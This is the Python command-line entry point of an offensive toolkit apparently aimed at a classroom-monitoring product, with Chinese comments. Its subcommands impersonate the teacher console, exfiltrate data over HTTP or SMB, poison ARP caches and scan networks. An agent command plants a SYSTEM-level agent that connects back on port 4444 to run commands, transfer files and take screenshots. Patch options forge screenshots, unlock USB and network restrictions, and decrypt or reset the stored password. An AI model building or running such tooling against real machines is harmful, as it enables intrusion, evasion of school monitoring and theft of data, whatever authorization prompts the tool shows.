# -*- coding: utf-8 -*-
"""命令行入口：oseasy <子命令>。与 GUI 共享同一套 services/patch 实现。"""
from __future__ import annotations

import argparse
import json
import os
import sys


def _log(text, tag="info"):
    """统一日志出口：tag 为 err/warn 时写 stderr，其余写 stdout。

    GUI 侧有自己的日志面板，这里只服务 CLI；保留 tag 形参是为了调用点统一。
    """
    if tag in ("err", "warn"):
        print(text, file=sys.stderr)
    else:
        print(text)


def _read_bytes(path):
    with open(path, "rb") as fh:
        return fh.read()


def _write_bytes(path, data):
    with open(path, "wb") as fh:
        fh.write(data)


def _parse_fields(items):
    """把 --field name=value 列表转成 dict，非法写法直接报错而不是静默丢弃。"""
    values = {}
    for item in items or []:
        if "=" not in item:
            raise ValueError("--field 需要 name=value 形式，得到 %r" % item)
        name, _, value = item.partition("=")
        name = name.strip()
        if not name:
            raise ValueError("--field 的字段名不能为空：%r" % item)
        values[name] = value
    return values


def _targets_of(args, net):
    targets = net.parse_targets(args.targets) if args.targets else [args.host]
    if not targets:
        _log("没有有效目标", "err")
    return targets


def _send_to_targets(send_one, targets, obj, port, timeout, want_reply, label):
    """批量发送同一报文并打印结果；mmpc 与 liss 共用（原先两处逐行重复）。"""
    sent = failed = replies = 0
    for idx, host in enumerate(targets, 1):
        prefix = "[%d/%d] " % (idx, len(targets)) if len(targets) > 1 else ""
        res = send_one(host, port, obj, timeout=timeout, want_reply=want_reply)
        if res["error"]:
            failed += 1
            _log("%s%s 失败: %s" % (prefix, host, res["error"]), "err")
            continue
        sent += 1
        _log("%s%s → %s (%d B)" % (prefix, host, label, res["bytes"]))
        for rep in res["replies"]:
            source = rep.get("from")
            replies += 1
            _log("    <- %s %r" % (source, rep["text"]) if source
                 else "    <- %r" % rep["text"])
        if want_reply and not res["replies"]:
            _log("    <- 无回包（超时）", "warn")
    if len(targets) > 1:
        _log("汇总: %d 个目标，成功 %d，失败 %d，回包 %d"
             % (len(targets), sent, failed, replies))
    return 0 if sent else 1


# ---------------------------------------------------------------------------
# 子命令
# ---------------------------------------------------------------------------
def cmd_selftest(_args):
    from .gui import app as gui_app
    return gui_app.selftest()


def cmd_teacher(args):
    from .core.protocol import frame_line
    from .services import teacher as T

    def on_frame(direction, cmd, f1, f2, f3, payload, note=""):
        _log(frame_line(">>" if direction == "out" else "<<", cmd, f1, f2, f3, payload))

    opts = T.TeacherOptions(
        listen=args.listen, handshake=args.handshake, teacher_ip=args.teacher_ip,
        student_ip=args.student_ip, student_name=args.student_name,
        controller_port=args.controller_port, policy=args.policy,
        script=args.script, replay=args.replay, heartbeat=args.heartbeat,
        duration=args.duration, once=args.once,
        broadcast_channel=args.broadcast_channel,
        broadcast_interval=args.broadcast_interval)
    srv = T.TeacherServer(opts, on_log=_log, on_frame=on_frame)
    srv.start()
    try:
        while srv.running:
            # 用 stop_evt 等待而不是 sleep 轮询：可被 Ctrl-C 与 stop() 立即唤醒
            srv.stop_evt.wait(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        srv.stop()
    return 0


def cmd_student(args):
    from .core.protocol import frame_line
    from .services import student as S

    def on_frame(direction, cmd, f1, f2, f3, payload, note=""):
        _log(frame_line("<<", cmd, f1, f2, f3, payload))

    opts = S.StudentOptions(server=args.server, ip=args.ip, user=args.user,
                            pc=args.pc, mac=args.mac, seat=args.seat,
                            heartbeat=args.heartbeat, jpeg_path=args.jpeg,
                            allow_exec=args.exec, exec_timeout=args.exec_timeout)
    client = S.StudentClient(opts, on_log=_log, on_frame=on_frame)
    client.start()
    try:
        import time
        time.sleep(args.timeout)
    finally:
        client.stop()
    return 0


def cmd_zero(args):
    from .services import zero_file as Z

    opts = Z.ZeroFileOptions(listen=args.listen, teacher_ip=args.teacher_ip,
                             exfil=args.exfil, http_bind=args.http_bind,
                             http_url=args.http_url, smb_share=args.smb_share,
                             policy=args.policy, wait=args.wait, linger=args.linger)
    op = Z.ZeroFileOperator(opts, on_log=_log).start()
    try:
        if not op.server.clients:
            _log("等待学生连接 %ss …" % args.wait)
            op.wait_for_student(args.wait)
        if op.server.clients:
            op.send_commands(args.cmd)
        else:
            _log("没有学生连接", "err")
        if args.linger > 0:
            import time
            time.sleep(args.linger)
    finally:
        op.stop()
    return 0


def cmd_mmpc(args):
    from .catalog import mmpc9030 as M
    from .core import net as NET
    from .services import mmpc9030 as S

    if args.list_presets:
        _log("key                风险   步骤  名称")
        for preset in M.PRESETS:
            _log("%-18s %-5s %-5d %s" % (preset["key"], preset["risk"],
                                         len(preset["steps"]), preset["name"]))
        return 0

    targets = _targets_of(args, NET)
    if not targets:
        return 2

    if args.preset:
        preset = M.preset(args.preset)
        if preset is None:
            _log("未知预设: %s（可用: %s）"
                 % (args.preset, ", ".join(p["key"] for p in M.PRESETS)), "err")
            return 2
        if preset["risk"] in ("高", "极高") and not args.yes:
            _log("预设「%s」风险为 %s，需加 --yes 确认已获授权。"
                 % (preset["name"], preset["risk"]), "err")
            return 2
        workers = max(1, int(args.workers or 16))
        _log("预设「%s」→ %d 个目标，%d 个步骤，并发 %d（同一目标内步骤仍严格按序）"
             % (preset["name"], len(targets), len(preset["steps"]), workers))
        try:
            out = S.run_preset_many(preset, targets, port=args.port,
                                    timeout=args.timeout, workers=workers)
        except Exception as exc:                                  # noqa: BLE001
            _log("执行失败: %s" % exc, "err")
            return 1
        total_fail = 0
        for host, rows in out:
            _log("[%s]" % host)
            for step, res in rows:
                if res["error"]:
                    total_fail += 1
                    _log("  %-18s 失败: %s" % (step["type"], res["error"]), "err")
                    continue
                _log("  %-18s 已发送 (%d B)" % (step["type"], res["bytes"]))
                for rep in res["replies"]:
                    _log("      <- %r" % rep["text"])
        return 0 if not total_fail else 1

    if not args.type:
        _log("需要 --type，或使用 --preset / --list-presets", "err")
        return 2
    cmd = M.get(args.type)
    if cmd is None:
        _log("未知命令: %s" % args.type, "err")
        return 2
    try:
        values = json.loads(args.json) if args.json else _parse_fields(args.field)
    except ValueError as exc:
        _log("参数解析失败: %s" % exc, "err")
        return 2
    try:
        obj = S.build_payload(cmd, values)
    except ValueError as exc:
        _log("字段不合法: %s" % exc, "err")
        return 2
    ok, _size, msg = S.check_payload(obj)
    _log(S.serialize(obj))
    if not ok:
        _log(msg, "err")
        return 2
    return _send_to_targets(S.send_one, targets, obj, args.port, args.timeout,
                            bool(args.reply), cmd["type"])


def cmd_regress(args):
    from .services import mmpc_regress
    return mmpc_regress.run_regress(args.outdir, on_log=_log)


def cmd_liss(args):
    from .catalog import lisshelper8045 as L
    from .core import net as NET
    from .services import lisshelper as LS

    if args.probe:
        if args.targets:
            _log("探针按单个目标运行，--targets 已忽略（当前 --host=%s）" % args.host, "warn")
        summary = LS.probe(args.outdir, host=args.host, on_log=_log)
        status = summary.get("status") if isinstance(summary, dict) else str(summary)
        _log("探针状态: %s（详见 %s/summary.md）" % (status, args.outdir))
        return 0 if status in ("PASS", "BLOCKED") else 1

    cmd = L.get(args.type)
    if cmd is None:
        _log("未知命令: %s" % args.type, "err")
        return 2
    try:
        values = json.loads(args.json) if args.json else {}
    except ValueError as exc:
        _log("--json 解析失败: %s" % exc, "err")
        return 2
    obj = LS.build_payload(cmd, values)
    targets = _targets_of(args, NET)
    if not targets:
        return 2
    return _send_to_targets(LS.send_one, targets, obj, args.port, args.timeout,
                            bool(cmd.get("replies")), cmd["type"])


def cmd_arp(args):
    from .services import arp as A
    if args.action == "lab":
        return A.run_lab(out_path=args.out, keep=args.keep)
    if args.action == "poison":
        frame = A.poison(args.iface, args.victim, args.victim_mac, args.teacher_ip,
                         interval=args.interval, count=args.count,
                         dry_run=args.dry_run, on_log=_log)
        if args.dry_run:
            _log(frame.hex())
        return 0
    if args.action == "restore":
        A.restore(args.iface, args.victim, args.victim_mac, args.teacher_ip,
                  args.teacher_mac, on_log=_log)
        return 0
    return 2


def cmd_scan(args):
    from .core import net as NET
    from .services import discovery as D

    if not args.yes:
        if sys.stdin.isatty():
            ans = input("将扫描本机所在网段（仅限已授权网络）。继续? [y/N] ")
            if ans.strip().lower() not in ("y", "yes"):
                return 1
        else:
            _log("非交互运行需加 --yes 确认仅扫描已授权网段。", "err")
            return 2
    try:
        targets = D.scan_targets(
            cidr=args.cidr or None,
            targets=NET.parse_targets(args.targets) if args.targets else None)
    except Exception as exc:                                      # noqa: BLE001
        _log("目标错误: %s" % exc, "err")
        return 2
    rows = D.scan(targets=targets, mode=args.mode, timeout=args.timeout,
                  workers=args.workers, mmpc_port=args.mmpc_port,
                  liss_port=args.liss_port, teacher_port=args.teacher_port,
                  on_error=lambda msg: _log("探测告警: %s" % msg, "warn"))
    if args.os_easy_only:
        rows = [r for r in rows if r["kind"] == "os-easy"]
    if args.json:
        with open(args.json, "w", encoding="utf-8") as fh:
            json.dump(rows, fh, ensure_ascii=False, indent=1)
    if args.print_hosts:
        for row in rows:
            print(row["ip"])
        _log("共 %d 台" % len(rows))
    else:
        print(D.format_table(rows))
    return 0


# ---------------------------------------------------------------------------
# patch：每个操作一个函数（原先 141 行的 if 长链）
# ---------------------------------------------------------------------------
def _patch_tables():
    from .patch import tables
    sols = dict((s["key"], s) for s in tables.SOLUTIONS)
    mems_key = dict((m["key"], m) for m in tables.MEM_PATCHES)
    mems_num = dict((m["num"], m) for m in tables.MEM_PATCHES)
    return tables, sols, mems_key, mems_num


def _patch_list(d):
    from .patch import verify
    rep = verify.report(d)
    _log("%-22s %-28s %s" % ("key", "state", "target"))
    for row in rep["solutions"] + rep["extra"]:
        _log("%-22s %-28s %s" % (row["key"], row.get("state", ""),
                                 ",".join(row.get("files") or [])))
    for row in rep["mem"]:
        _log("%-22s %-28s %s" % (row["key"], "运行时补丁",
                                 "%s@rva=0x%x" % (row["module"], row["rva"])))
    mmpc = rep["mmpc"] or {}
    if mmpc:
        _log("%-22s %-28s %s" % ("mmpc_file", mmpc.get("state", ""),
                                 ",".join(mmpc.get("files") or [])))
    stat = verify.summary(rep)
    _log("# 共 %d 项：可应用 %d / 已修改 %d / 缺失 %d / 异常 %d"
         % (stat["total"], stat["apply"], stat["applied"], stat["missing"], stat["bad"]))
    return 0


def _patch_apply(args, d, tables, sols):
    from .patch import engine, verify
    if args.apply:
        keys = [k.strip() for k in args.apply.split(",") if k.strip()]
    else:
        keys = ([s["key"] for s in tables.SOLUTIONS]
                + [t["key"] for t in tables.EXTRA_TARGETS])
    if args.dry_run:
        _log("dry-run：只报告将要改动的内容，不写文件")
    failed = 0
    for key in keys:
        sol = sols.get(key)
        if sol:
            if args.dry_run:
                state, _tag = engine.solution_state_for_dir(d, sol)
                _log("%s: [dry] 当前 %s → %s"
                     % (key, state, "将修改" if state == "未修改" else "跳过"))
                continue
            ok, msg = engine.apply_solution(d, sol)
            _log("%s: %s %s" % (key, "OK" if ok else "FAIL", msg), "info" if ok else "err")
            failed += 0 if ok else 1
            continue
        tgt = engine.target_for(key)
        if tgt:
            if args.dry_run:
                state, _tag = engine.target_state(d, tgt)
                _log("%s: [dry] 当前 %s" % (key, state))
                continue
            ok = bool(engine.apply_target(d, tgt, _log))
            _log("%s: %s" % (key, "OK" if ok else "FAIL"), "info" if ok else "err")
            failed += 0 if ok else 1
            continue
        if key == "mmpc_file":
            if args.dry_run:
                _log("mmpc_file: [dry] 跳过（需先停 MMPC 服务）")
                continue
            ok = bool(engine.mmpc_file_patch(d, _log))
            failed += 0 if ok else 1
            continue
        _log("未知目标: %s" % key, "err")
        failed += 1
    verify.invalidate(d)
    return 0 if not failed else 1


def _patch_restore(args, d, sols):
    from .patch import engine, verify
    failed = 0
    for key in [k.strip() for k in args.restore.split(",") if k.strip()]:
        sol = sols.get(key)
        if sol:
            ok, msg = engine.restore_solution(d, sol)
            _log("%s: %s" % (key, msg), "info" if ok else "err")
            failed += 0 if ok else 1
            continue
        tgt = engine.target_for(key)
        if tgt:
            ok = bool(engine.restore_target(d, tgt, _log))
            failed += 0 if ok else 1
            continue
        if key == "mmpc_file":
            failed += 0 if engine.mmpc_file_restore(d, _log) else 1
            continue
        _log("未知目标: %s" % key, "err")
        failed += 1
    # 还原后必须失效校验缓存，否则下一次 report 还是旧状态
    verify.invalidate(d)
    return 0 if not failed else 1


def _patch_export(args, d):
    from .patch import verify
    rep = verify.report(d)
    blob = json.dumps({"dir": d, "summary": verify.summary(rep), "report": rep},
                      ensure_ascii=False, indent=1, default=str)
    if args.export == "-":
        print(blob)
    else:
        with open(args.export, "w", encoding="utf-8") as fh:
            fh.write(blob)
        _log("报告已导出 %s" % args.export)
    return 0


def _patch_backups(d):
    from .patch import verify
    rows = verify.backup_files(d)
    for row in rows:
        _log("%-34s %10s  %s" % (row["name"], row["size"],
                                 "原文件存在" if row["original_exists"] else "原文件缺失"))
    _log("# %d 个备份文件" % len(rows))
    return 0


def _patch_rollback(d):
    from .patch import verify
    rows = verify.backup_files(d)
    if not rows:
        _log("该目录没有备份文件（.bak）", "err")
        return 1
    ok_all = True
    for row in rows:
        ok, msg = verify.restore_backup(row["path"], row["original"])
        _log(msg, "info" if ok else "err")
        ok_all = ok_all and ok
    verify.invalidate(d)
    return 0 if ok_all else 1


def _patch_mem(args, key, enable, mems_key, mems_num):
    from .patch import memory
    spec = mems_key.get(key) or mems_num.get(key)
    if not spec:
        _log("未知编号: %s（可用 key 或编号，如 maxconnect / ⑥）" % key, "err")
        return 2
    return 0 if memory.mem_patch_full(spec, _log, enable=enable) else 1


def _patch_crypto(args):
    from .patch import crypto
    passphrase, src = crypto.passphrase(args.student_exe or None, args.conf)
    if args.crypto_read:
        _log("passphrase: %s" % src)
        blob = bytes.fromhex(crypto.conf_field(_read_bytes(args.conf)))
        _log("password: %r" % crypto.decrypt(blob, passphrase).decode("utf-8", "replace"))
        return 0
    blob = crypto.encrypt(args.crypto_set.encode("utf-8"), passphrase)
    sig = crypto.conf_write(args.conf, blob, resign=True)
    _log("written, sig=%s" % sig)
    return 0


def _patch_broadcast(args):
    from .patch import broadcast
    src, dst = args.broadcast
    data = bytearray(_read_bytes(src))
    points = broadcast.SCHEMES[args.scheme]
    errs = broadcast.verify_points(data, points)
    if errs:
        for item in errs:
            _log(item, "err")
        return 1
    applied = broadcast.apply_points(data, points)
    if args.dry_run:
        _log("dry-run: %d points" % len(applied))
        return 0
    _write_bytes(dst, bytes(data))
    _log("written %s (%d points)" % (dst, len(applied)))
    return 0


def cmd_patch(args):
    from .patch import engine, runtime_unlock, shellcode, verify

    d = args.dir
    tables, sols, mems_key, mems_num = _patch_tables()

    if args.verify:
        print(verify.format_report(verify.report(d)))
        return 0
    if args.list:
        return _patch_list(d)
    if args.apply is not None or args.apply_safe:
        return _patch_apply(args, d, tables, sols)
    if args.restore:
        return _patch_restore(args, d, sols)
    if args.export:
        return _patch_export(args, d)
    if args.backups:
        return _patch_backups(d)
    if args.rollback_all:
        return _patch_rollback(d)
    if args.mem:
        return _patch_mem(args, args.mem, True, mems_key, mems_num)
    if args.mem_restore:
        return _patch_mem(args, args.mem_restore, False, mems_key, mems_num)
    if args.mmpc_file:
        ok = bool(engine.mmpc_file_patch(d, _log))
        verify.invalidate(d)
        return 0 if ok else 1
    if args.fake_screen:
        tgt = engine.target_for("screencap_fake")
        ok = shellcode.apply_fake_screen(d, tgt, args.fake_screen, _log,
                                         allow_unverified=args.allow_unverified)
        return 0 if ok else 1
    if args.usb_unlock:
        return 0 if runtime_unlock.usb_unlock_full(_log) else 1
    if args.net_unlock:
        return 0 if runtime_unlock.net_enable_full(_log) else 1
    if args.crypto_read or args.crypto_set:
        return _patch_crypto(args)
    if args.broadcast:
        return _patch_broadcast(args)
    _log("没有指定操作，使用 --list / --verify 先看状态")
    return 0


def cmd_pcap(args):
    from .capture import pcap
    return pcap.main([args.action] + args.pcaps + ["-o", args.outdir])


def cmd_agent(args):
    """投放 SYSTEM Agent 并执行一次性命令（CLI 与 GUI 共用 services/agent.py）。"""
    from .core.protocol import local_ip
    from .services import agent as A
    from .services import mmpc9030 as S

    if not args.yes:
        _log("投放 Agent 属高风险动作：确认目标已获授权后加 --yes 再执行", "err")
        return 2
    host = (args.host or "").strip()
    if not host:
        _log("缺少 --host", "err")
        return 2
    ip = args.local_ip or local_ip()
    auto = not args.no_auto_port
    sess = A.AgentSession(bind=args.bind,
                          http_port=0 if auto else args.http_port,
                          rev_port=0 if auto else args.rev_port,
                          accept_timeout=args.wait, on_log=_log,
                          mode=args.mode, interp=args.interp)
    try:
        ports = sess.start(ip)
        _log("本机 %s；端口 脚本 %d / 反连 %d；模式 %s"
             % (ip, ports["http"], ports["rev"], args.mode))
        cmd3 = sess.cmd3(ip)
        _log("启动命令: %s" % cmd3)
        res = S.deploy_agent_cmd3(host, cmd3)
        _log("killallproc → %s sent=%s err=%s"
             % (host, res.get("sent"), res.get("error")))
        if not res.get("sent"):
            return 1
        _log("等待 Agent 反连 %s:%d（最多 %ss）…" % (ip, ports["rev"], args.wait))
        if not sess.wait(args.wait):
            _log("等待失败: %s" % (sess.error or "未知原因"), "err")
            return 1
        agent = sess.agent
        _log("已连接: %s" % (agent.greeting or ""))
        if args.info or not any([args.exec_cmd, args.ls, args.get, args.put, args.shot]):
            _log("identity: %s" % " | ".join(agent.info()))
        for cmd in (args.exec_cmd or []):
            _log("$ %s" % cmd)
            print(agent.exec_cmd(cmd).rstrip())
        if args.ls:
            for entry in agent.ls(args.ls):
                _log("  %-40s %10s  %s"
                     % (entry["name"],
                        "-" if entry["dir"] else S.natural_size(entry["size"]),
                        S.ticks_to_str(entry["ticks"])))
        if args.get:
            remote, local = args.get
            local = local or os.path.basename(remote.replace("\\", "/"))
            n = agent.download(remote, local)
            _log("下载 %s → %s (%s)" % (remote, local, S.natural_size(n)))
        if args.put:
            local, remote = args.put
            remote = remote or os.path.basename(local)
            n = agent.put_file(local, remote)
            _log("上传 %s → %s (%s)" % (local, remote, S.natural_size(n)))
        if args.shot:
            data = agent.shot()
            _write_bytes(args.shot, data)
            _log("截图 %s (%s)" % (args.shot, S.natural_size(len(data))))
        return 0
    finally:
        sess.stop()


# ---------------------------------------------------------------------------
# 参数
# ---------------------------------------------------------------------------
def _add_target_args(parser, default_port, default_timeout):
    """mmpc 与 liss 共用的目标参数（原先两处重复声明）。"""
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--targets", default="",
                        help="批量目标：逗号/分号/空格分隔，支持 10.0.0.5-20 或 10.0.0.5-10.0.0.9")
    parser.add_argument("--port", type=int, default=default_port)
    parser.add_argument("--json", default=None, help="字段 JSON，如 '{\"teaIp\":\"10.0.0.1\"}'")
    parser.add_argument("--timeout", type=float, default=default_timeout)


def build_parser():
    p = argparse.ArgumentParser(prog="oseasy", description="OsEasy-ToolKit CLI")
    sub = p.add_subparsers(dest="cmd", required=True)

    sub.add_parser("selftest").set_defaults(func=cmd_selftest)
    sub.add_parser("gui").set_defaults(func=_cmd_gui)

    t = sub.add_parser("teacher")
    t.add_argument("--listen", default="0.0.0.0:9003")
    t.add_argument("--handshake", action="store_true")
    t.add_argument("--teacher-ip")
    t.add_argument("--student-ip")
    t.add_argument("--student-name")
    t.add_argument("--controller-port", type=int, default=8040)
    t.add_argument("--policy", default="none", choices=["none", "clear", "default"])
    t.add_argument("--script")
    t.add_argument("--replay")
    t.add_argument("--heartbeat", type=float, default=5.0)
    t.add_argument("--duration", type=float, default=0)
    t.add_argument("--once", action="store_true")
    t.add_argument("--broadcast-channel", type=int, default=0)
    t.add_argument("--broadcast-interval", type=float, default=3.0)
    t.set_defaults(func=cmd_teacher)

    s = sub.add_parser("student")
    s.add_argument("--server", default="127.0.0.1:9003")
    s.add_argument("--ip")
    s.add_argument("--user")
    s.add_argument("--pc")
    s.add_argument("--mac")
    s.add_argument("--seat", type=int, default=10)
    s.add_argument("--heartbeat", type=float, default=0)
    s.add_argument("--jpeg", default=None)
    s.add_argument("--exec", action="store_true")
    s.add_argument("--exec-timeout", type=float, default=30)
    s.add_argument("--timeout", type=float, default=60)
    s.set_defaults(func=cmd_student)

    z = sub.add_parser("zero")
    z.add_argument("--listen", default="0.0.0.0:9003")
    z.add_argument("--teacher-ip", default=None)
    z.add_argument("--cmd", action="append", default=[])
    z.add_argument("--exfil", default="http", choices=["http", "smb", "none"])
    z.add_argument("--http-bind", default="0.0.0.0:8080")
    z.add_argument("--http-url")
    z.add_argument("--smb-share")
    z.add_argument("--policy", default="none", choices=["none", "clear", "default"])
    z.add_argument("--wait", type=float, default=120)
    z.add_argument("--linger", type=float, default=5)
    z.set_defaults(func=cmd_zero)

    m = sub.add_parser("mmpc")
    _add_target_args(m, 9030, 1.5)
    m.add_argument("--type", default=None)
    m.add_argument("--preset", default=None, help="执行预设组合（见 --list-presets）")
    m.add_argument("--workers", type=int, default=16,
                   help="批量并发目标数（同一目标内步骤仍按序）")
    m.add_argument("--list-presets", action="store_true")
    m.add_argument("--yes", action="store_true", help="预设风险为高/极高时确认已获授权")
    m.add_argument("--field", action="append", default=[], help="字段 name=value，可重复")
    m.add_argument("--reply", action="store_true")
    m.set_defaults(func=cmd_mmpc)

    r = sub.add_parser("mmpc-regress")
    r.add_argument("outdir", nargs="?", default=".")
    r.set_defaults(func=cmd_regress)

    ls = sub.add_parser("liss")
    _add_target_args(ls, 8045, 1.2)
    ls.add_argument("--type", default="check-liss-sdk")
    ls.add_argument("--probe", action="store_true")
    ls.add_argument("--outdir", default="probe8045_output")
    ls.set_defaults(func=cmd_liss)

    a = sub.add_parser("arp")
    a.add_argument("action", choices=["poison", "restore", "lab"])
    a.add_argument("--iface", default="eth0")
    a.add_argument("--victim", default="10.13.0.57")
    a.add_argument("--victim-mac", default="02:00:00:00:00:0b")
    a.add_argument("--teacher-ip", default="10.13.0.200")
    a.add_argument("--teacher-mac", default="02:00:00:00:00:0c")
    a.add_argument("--interval", type=float, default=2.0)
    a.add_argument("--count", type=int, default=0)
    a.add_argument("--dry-run", action="store_true")
    a.add_argument("--out", default="/tmp/arp_lab.json")
    a.add_argument("--keep", action="store_true")
    a.set_defaults(func=cmd_arp)

    sc = sub.add_parser("scan")
    sc.add_argument("--cidr", default="", help="网段，如 192.168.1.0/24；空=自动识别")
    sc.add_argument("--targets", default="", help="显式目标（逗号/范围），与 --cidr 互斥")
    sc.add_argument("--mode", default="udp9030",
                    choices=["udp9030", "udp8045", "os-easy", "auto", "icmp", "arp"])
    sc.add_argument("--timeout", type=float, default=0.7)
    sc.add_argument("--workers", type=int, default=64)
    sc.add_argument("--mmpc-port", type=int, default=9030)
    sc.add_argument("--liss-port", type=int, default=8045)
    sc.add_argument("--teacher-port", type=int, default=9003)
    sc.add_argument("--os-easy-only", action="store_true")
    sc.add_argument("--print-hosts", action="store_true", help="每行一个 IP，便于管道")
    sc.add_argument("--json", default=None)
    sc.add_argument("--yes", action="store_true", help="跳过授权确认（脚本用）")
    sc.set_defaults(func=cmd_scan)

    ag = sub.add_parser("agent")
    ag.add_argument("--host", required=True, help="目标 IP（已获授权）")
    ag.add_argument("--bind", default="0.0.0.0")
    ag.add_argument("--local-ip", default=None, help="本机回连地址（多网卡时指定）")
    ag.add_argument("--no-auto-port", action="store_true", help="关闭自动端口")
    ag.add_argument("--http-port", type=int, default=8080)
    ag.add_argument("--rev-port", type=int, default=4444)
    ag.add_argument("--wait", type=int, default=120, help="等待反连秒数")
    ag.add_argument("--mode", default="powershell", choices=["powershell", "python"],
                    help="目标端脚本模式")
    ag.add_argument("--interp", default="auto", choices=["auto", "python", "py -3", "python3"],
                    help="python 模式下使用的解释器")
    ag.add_argument("--info", action="store_true", help="打印目标身份信息")
    ag.add_argument("--exec", dest="exec_cmd", action="append", metavar="CMD")
    ag.add_argument("--ls", default=None, metavar="PATH")
    ag.add_argument("--get", nargs="+", metavar=("REMOTE", "LOCAL"))
    ag.add_argument("--put", nargs="+", metavar=("LOCAL", "REMOTE"))
    ag.add_argument("--shot", default=None, metavar="PNG")
    ag.add_argument("--yes", action="store_true", help="确认已获授权")
    ag.set_defaults(func=cmd_agent)

    pa = sub.add_parser("patch")
    pa.add_argument("--dir", default=".")
    # 所有操作互斥：否则同时给 --apply 与 --restore 时后者会被静默忽略
    op = pa.add_mutually_exclusive_group()
    op.add_argument("--list", action="store_true", help="列出可应用项与当前状态")
    op.add_argument("--verify", action="store_true", help="打印完整体检报告")
    op.add_argument("--apply", default=None, help="应用指定 key（逗号分隔）")
    op.add_argument("--apply-safe", action="store_true",
                    help="应用全部文件方案与扩展目标（不含需停服务的 MMPC 文件 patch）")
    op.add_argument("--restore", default=None, help="还原指定 key（逗号分隔）")
    op.add_argument("--backups", action="store_true", help="列出 .bak 备份")
    op.add_argument("--rollback-all", action="store_true", help="用全部 .bak 回滚")
    op.add_argument("--export", default=None, help="导出 JSON 报告，- 表示标准输出")
    op.add_argument("--mem", default=None, help="内存补丁：key 或编号（如 maxconnect / ⑥）")
    op.add_argument("--mem-restore", default=None, help="还原内存补丁：key 或编号")
    op.add_argument("--mmpc-file", action="store_true")
    op.add_argument("--fake-screen", default=None, help="假截图：BMP 路径")
    op.add_argument("--usb-unlock", action="store_true")
    op.add_argument("--net-unlock", action="store_true")
    op.add_argument("--crypto-read", action="store_true")
    op.add_argument("--crypto-set", default=None)
    op.add_argument("--broadcast", nargs=2, metavar=("IN", "OUT"))
    pa.add_argument("--scheme", default="E", choices=["B", "C", "E"])
    pa.add_argument("--conf", default="core.conf")
    pa.add_argument("--student-exe", default=None)
    pa.add_argument("--dry-run", action="store_true")
    pa.add_argument("--allow-unverified", action="store_true",
                    help="允许写入尚未通过真机验证的 payload（当前仅假截图），"
                         "会破坏学生端内存，只应在虚拟机里实验")
    pa.set_defaults(func=cmd_patch)

    pc = sub.add_parser("pcap")
    pc.add_argument("action", choices=["analyze", "small", "dissect9003", "media"])
    pc.add_argument("pcaps", nargs="+")
    pc.add_argument("-o", "--outdir", default="pcap_out")
    pc.set_defaults(func=cmd_pcap)

    return p


def _cmd_gui(_args):
    from .gui import app as gui_app
    return gui_app.main([])


def main(argv=None):
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        return args.func(args) or 0
    except KeyboardInterrupt:
        return 130
    except Exception as exc:                                      # noqa: BLE001
        print("error: %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
